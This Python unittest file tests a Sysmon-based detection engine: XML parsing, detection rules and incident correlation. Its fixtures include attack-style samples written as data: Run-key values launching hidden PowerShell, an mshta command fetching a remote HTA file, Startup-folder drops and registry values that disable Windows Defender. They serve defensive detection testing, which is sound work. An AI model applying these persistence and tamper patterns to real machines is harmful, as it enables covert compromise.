import unittest
from datetime import datetime, timedelta, timezone

from engine.analysis.process_tree import build_process_tree
from engine.correlation.engine import MAX_ROUTINE_EVENTS, correlate
from engine.detection.engine import detect
from engine.ingestion.sysmon import normalize_sysmon_event
from engine.ingestion.sysmon_xml import EVENT_NAMESPACE, SysmonXmlError, parse_sysmon_xml
from engine.models.event import SecurityEvent
from engine.storage.sqlite import SQLiteStorage

START = datetime(2026, 12, 1, 12, 0, tzinfo=timezone.utc)
RUN = r"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run" + "\\"
STARTUP = r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup" + "\\"
DEFENDER = r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" + "\\"


def activity_xml(event_id, record_id=50, **fields):
    data = {"UtcTime": "2026-12-01 12:00:00.000", "ProcessGuid": "{P}", "ProcessId": 10, "Image": r"C:\Apps\a.exe", **fields}
    items = "".join(f'<Data Name="{name}">{value}</Data>' for name, value in data.items())
    return (
        f'<Event xmlns="{EVENT_NAMESPACE}"><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>{event_id}</EventID>'
        f"<EventRecordID>{record_id}</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
        f"<Computer>PC</Computer></System><EventData>{items}</EventData></Event>"
    )


class NormalizeActivityTests(unittest.TestCase):
    def test_each_event_type_is_read_and_stored(self) -> None:
        samples = [
            ("11", {"TargetFilename": r"C:\a\b.exe"}, "file_creation", {"file_path": r"C:\a\b.exe"}),
            ("13", {"EventType": "SetValue", "TargetObject": RUN + "A", "Details": r"C:\a.exe"}, "registry_change",
             {"registry_key": RUN + "A", "registry_value": r"C:\a.exe"}),
            ("22", {"QueryName": "example.com", "QueryStatus": 0, "QueryResults": "192.0.2.1;"}, "dns_query",
             {"dns_query": "example.com", "dns_answer": "192.0.2.1;"}),
        ]
        with SQLiteStorage(":memory:") as storage:
            for number, (event_id, fields, category, expected) in enumerate(samples):
                with self.subTest(category=category):
                    event = normalize_sysmon_event(parse_sysmon_xml(activity_xml(event_id, number, **fields)))
                    storage.store_event(event)
                    stored = storage.get_event(f"sysmon:operational:{number}")
                    for item in (event, stored):
                        self.assertEqual((item.category, item.process, item.process_guid, item.host),
                                         (category, "a.exe", "{P}", "PC"))
                        self.assertEqual({name: getattr(item, name) for name in expected}, expected)

    def test_missing_details_are_unknown(self) -> None:
        guid = "{00000000-0000-0000-0000-000000000000}"
        event = normalize_sysmon_event(parse_sysmon_xml(activity_xml("22", ProcessGuid=guid, QueryResults="-")))
        self.assertIsNone(event.process_guid)
        self.assertIsNone(event.dns_query)
        self.assertIsNone(event.dns_answer)
        self.assertEqual(detect(event), [])

    def test_other_event_types_are_rejected(self) -> None:
        for event_id in ("2", "12", "14", "255"):
            with self.subTest(event_id=event_id), self.assertRaisesRegex(SysmonXmlError, "Unsupported"):
                parse_sysmon_xml(activity_xml(event_id))


# rule, detected examples, harmless examples. Each is (category, process, fields).
def file(process, path):
    return "file_creation", process, {"file_path": path}


def registry(process, key, value):
    return "registry_change", process, {"registry_key": key, "registry_value": value}


def dns(process, name):
    return "dns_query", process, {"dns_query": name}


CASES = {
    "DET-FILE-001": (
        [file("WINWORD.EXE", r"C:\Users\a\AppData\Local\Temp\start.bat"), file("excel.exe", r"C:\t\x.DLL")],
        [file("WINWORD.EXE", r"C:\Users\a\Documents\report.docx"), file("WINWORD.EXE", r"C:\t\exe"),
         file("WINWORD.EXE", r"C:\t\setup.exe.tmp"), file("chrome.exe", r"C:\Users\a\Downloads\setup.exe")],
    ),
    "DET-FILE-002": (
        [file("a.exe", STARTUP + "a.lnk"), file("explorer.exe", STARTUP + "run.scr"),
         file("a.exe", r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\a.exe")],
        [file("explorer.exe", STARTUP + "desktop.ini"), file("a.exe", r"C:\Startup\a.exe")],
    ),
    "DET-REG-001": (
        [registry("Teams.exe", RUN + "Teams", r"C:\Teams\Teams.exe"),
         registry("a.exe", r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce\a", "a.exe")],
        [registry("a.exe", r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunMRU\a", "cmd"),
         registry("a.exe", RUN + "a", ""), registry("a.exe", r"HKCU\Software\Demo\Run\a", "a.exe")],
    ),
    "DET-REG-002": (
        [registry("a.exe", RUN + "a", 'powershell.exe -w hidden -c "x"'),
         registry("a.exe", RUN + "a", r'"C:\Windows\System32\mshta.exe" http://example.invalid/a.hta'),
         registry("a.exe", RUN + "a", "cmd /c a.bat")],
        [registry("a.exe", RUN + "a", r"C:\Apps\cmder\cmder.exe"),
         registry("a.exe", RUN + "a", r"C:\Apps\powershell-helper\helper.exe")],
    ),
    "DET-REG-003": (
        [registry("a.exe", DEFENDER + "DisableAntiSpyware", "DWORD (0x00000001)"),
         registry("a.exe", DEFENDER + r"Real-Time Protection\DisableRealtimeMonitoring", "DWORD (0x00000001)")],
        [registry("a.exe", DEFENDER + "DisableAntiSpyware", "DWORD (0x00000000)"),
         registry("a.exe", DEFENDER + r"Signature Updates\Version", "DWORD (0x00000001)"),
         registry("a.exe", DEFENDER + "DisableAntiSpyware", "DWORD (0x00000010)")],
    ),
    "DET-DNS-001": (
        [dns("mshta.exe", "files.example.com"), dns("certutil.exe", "example.com."),
         dns("rundll32.exe", "notmicrosoft.com")],
        [dns("certutil.exe", "ctldl.windowsupdate.com"), dns("mshta.exe", "fileserver"), dns("mshta.exe", "nas.local"),
         dns("chrome.exe", "example.com")],
    ),
}


class ActivityRuleTests(unittest.TestCase):
    def test_attack_and_harmless_examples(self) -> None:
        for rule, (attacks, harmless) in CASES.items():
            for expected, examples in ((True, attacks), (False, harmless)):
                for category, process, fields in examples:
                    with self.subTest(rule=rule, expected=expected, process=process, **fields):
                        event = SecurityEvent("e", START, "sysmon", category, process=process, **fields)
                        self.assertEqual(rule in {item.rule_id for item in detect(event)}, expected)

    def test_run_value_gets_one_detection(self) -> None:
        event = SecurityEvent("e", START, "sysmon", "registry_change", registry_key=RUN + "a", registry_value="cmd /c a")
        self.assertEqual([item.rule_id for item in detect(event)], ["DET-REG-002"])


class ActivityCorrelationTests(unittest.TestCase):
    def setUp(self) -> None:
        self.storage = SQLiteStorage(":memory:")
        self.number = 0

    def tearDown(self) -> None:
        self.storage.close()

    def add(self, category, process, guid, parent=None, parent_guid=None, **fields):
        self.number += 1
        event = SecurityEvent(
            event_id=guid if category == "process_creation" else f"{category}-{self.number}",
            timestamp=START + timedelta(seconds=self.number), source_type="sysmon", category=category, host="PC",
            process=process, process_guid=guid, parent_process=parent, parent_process_guid=parent_guid, **fields,
        )
        detections = detect(event)
        self.storage.store_event(event)
        for item in detections:
            self.storage.store_detection(item)
        return correlate(event, detections, self.storage).incident

    def start(self, process, guid, parent, parent_guid, command_line=""):
        return self.add("process_creation", process, guid, parent, parent_guid, command_line=command_line)

    def test_detected_activity_brings_its_process_and_parents(self) -> None:
        self.start("cmd.exe", "shell", "explorer.exe", "desktop")
        self.start("a.exe", "a", "cmd.exe", "shell")
        incident = self.add("registry_change", "a.exe", "a", registry_key=RUN + "a", registry_value="cmd /c a")
        self.assertEqual(len(incident.event_ids), 3)
        self.assertLessEqual({"shell", "a"}, set(incident.event_ids))
        child = self.start("b.exe", "b", "a.exe", "a")
        self.assertEqual(child.incident_id, incident.incident_id)

    def test_attack_without_command_lines_is_one_incident(self) -> None:
        self.start("WINWORD.EXE", "word", "explorer.exe", "desktop")
        first = self.add("file_creation", "WINWORD.EXE", "word", file_path=r"C:\t\a.exe")
        self.start("a.exe", "a", "WINWORD.EXE", "word")
        last = self.add("registry_change", "a.exe", "a", registry_key=DEFENDER + "DisableAntiSpyware",
                        registry_value="DWORD (0x00000001)")
        self.assertEqual(first.incident_id, last.incident_id)
        self.assertEqual(len(last.event_ids), 4)

    def test_explorer_writing_a_value_does_not_pull_in_the_desktop(self) -> None:
        self.start("explorer.exe", "desktop", "userinit.exe", "init")
        self.start("before.exe", "before", "explorer.exe", "desktop")
        incident = self.add("registry_change", "explorer.exe", "desktop", registry_key=RUN + "a", registry_value="cmd /c a")
        self.assertEqual(len(incident.event_ids), 1)
        self.assertIsNone(self.start("after.exe", "after", "explorer.exe", "desktop"))
        self.assertIsNone(self.add("dns_query", "explorer.exe", "desktop", dns_query="example.com"))

    def test_routine_activity_joins_only_for_suspicious_processes(self) -> None:
        self.start("cmd.exe", "shell", "explorer.exe", "desktop")
        self.start("powershell.exe", "ps", "cmd.exe", "shell", "powershell -enc AAAA")
        self.assertIsNone(self.add("file_creation", "cmd.exe", "shell", file_path=r"C:\t\log.txt"))
        self.assertIsNotNone(self.add("file_creation", "powershell.exe", "ps", file_path=r"C:\t\a.txt"))

    def test_routine_activity_is_limited_but_detections_are_kept(self) -> None:
        self.start("powershell.exe", "ps", "explorer.exe", "desktop", "powershell -enc AAAA")
        for index in range(MAX_ROUTINE_EVENTS + 5):
            self.add("file_creation", "powershell.exe", "ps", file_path=rf"C:\t\{index}.txt")
        self.assertEqual(len(self.storage.recent_incidents()[0].event_ids), MAX_ROUTINE_EVENTS + 1)
        incident = self.add("file_creation", "powershell.exe", "ps", file_path=STARTUP + "a.lnk")
        self.assertEqual(len(incident.event_ids), MAX_ROUTINE_EVENTS + 2)

    def test_limit_also_applies_to_activity_saved_earlier(self) -> None:
        self.start("a.exe", "a", "cmd.exe", "shell")
        for index in range(MAX_ROUTINE_EVENTS + 5):
            self.add("file_creation", "a.exe", "a", file_path=rf"C:\t\{index}.txt")
        incident = self.add("registry_change", "a.exe", "a", registry_key=RUN + "a", registry_value="cmd /c a")
        self.assertEqual(len(incident.event_ids), MAX_ROUTINE_EVENTS + 2)

    def test_tree_shows_activity_under_its_process(self) -> None:
        self.start("a.exe", "a", "cmd.exe", "shell")
        incident = self.add("registry_change", "a.exe", "a", registry_key=RUN + "a", registry_value="cmd /c a")
        detail = self.storage.get_incident_detail(incident.incident_id)
        nodes = {node.process: node for node in build_process_tree(detail.events, detail.detections)}
        self.assertEqual(nodes["a.exe"].activity[0].registry_key, RUN + "a")
        self.assertEqual(nodes["a.exe"].detections[0].rule_id, "DET-REG-002")


if __name__ == "__main__":
    unittest.main()
